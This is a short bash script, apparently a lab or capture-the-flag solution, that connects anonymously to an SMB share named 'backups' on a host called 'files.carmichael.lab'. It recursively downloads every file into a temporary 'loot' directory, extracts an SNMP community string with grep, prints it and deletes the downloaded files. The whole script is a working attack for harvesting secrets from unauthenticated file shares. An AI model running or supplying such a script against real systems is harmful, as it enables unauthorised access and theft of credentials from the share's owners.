#!/bin/bash

TARGET="files.carmichael.lab"
SHARE="backups"
LOOT_DIR=$(mktemp -d)

smbclient "//${TARGET}/${SHARE}" -N \
    -c "recurse ON; prompt OFF; lcd ${LOOT_DIR}; mget *" >/dev/null 2>&1

SECRET=$(grep -rhE "^SNMP_COMMUNITY=" "${LOOT_DIR}" 2>/dev/null | head -n1)

echo "${SECRET}"

rm -rf "${LOOT_DIR}"
